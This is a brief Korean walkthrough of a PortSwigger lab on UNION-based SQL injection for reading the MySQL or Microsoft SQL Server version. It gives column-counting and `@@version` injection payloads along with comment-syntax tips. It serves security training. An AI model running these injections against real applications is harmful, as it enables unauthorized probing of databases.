# UNION 공격으로 MySQL·MSSQL 버전 조회

- 원문: [Lab](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-mysql-microsoft)
- 주제: SQL injection · 난이도: 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수는 인스턴스마다 다를 수 있으니 직접 확인하며 값을 맞추세요.

## 목표

MySQL 또는 Microsoft SQL Server의 버전을 화면에 띄운다.

## 풀이

1. 컬럼 수 확인 (이 랩은 2개).

   ```
   ' ORDER BY 2--
   ' UNION SELECT NULL,NULL--
   ```

2. 버전 조회 — 두 DB 모두 `@@version`.

   ```
   ' UNION SELECT @@version, NULL-- -
   ```

## 포인트

- MySQL에서 `--` 주석은 **뒤에 공백이 필요**하다. Burp에서는 `-- -` 또는 `#`(URL에서는 `%23`)을 쓴다.
